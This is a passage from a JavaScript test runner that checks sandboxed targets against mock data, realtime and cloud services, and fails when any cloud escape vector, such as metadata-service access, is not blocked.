      if (r.status !== 200) throw new Error(`cloud attack route failed: ${r.status} ${r.body}`);
      const j = JSON.parse(r.body);
      const escaped = Object.entries(j.vectors).filter(([, v]) => v === "ESCAPED");
      if (escaped.length > 0 || !j.s3Ok) {
        throw new Error(`CLOUD ESCAPE: ${JSON.stringify(escaped)} s3Ok=${j.s3Ok}`);
      }
      return { blockedVectors: Object.keys(j.vectors).length, imds: j.vectors.imds, s3Ok: j.s3Ok };
    },
  },
];

const results = [];
try {
  for (const t of TARGETS) {
    if (onlySet && !onlySet.has(t.id)) continue;
    process.stdout.write(`==> [${t.id}] ${t.name} ... `);
    const t0 = performance.now();
    try {
      const res = await runBoxTarget(t, decoys);
      const ms = Math.round(performance.now() - t0);
      results.push({ id: t.id, name: t.name, ok: true, ms, ...res });
      console.log(`PASS (${ms}ms, deps=${res.depCount})`);
    } catch (e) {
      const ms = Math.round(performance.now() - t0);
      results.push({ id: t.id, name: t.name, ok: false, ms, err: String(e?.message ?? e) });
      console.log(`FAIL (${ms}ms)`);
      console.log(`    ${e?.message ?? e}`);
    }
  }
} finally {
  await mockPg.close();
  await mockMongo.close();
  await mockWs.close();
  await mockBullRedis.close();
  await mockKafka.close();
  await mockS3.close();
  await mockIngest.close();
  await decoys.close();
}

if (jsonOut) {
  fs.writeFileSync(jsonOut, JSON.stringify(results, null, 2));
  console.log(`\nWrote JSON results to ${jsonOut}`);
}

const passed = results.filter((r) => r.ok).length;
console.log(`\nSummary: ${passed}/${results.length} Wave 5 data/realtime/cloud targets passed`);
if (passed !== results.length) process.exit(1);
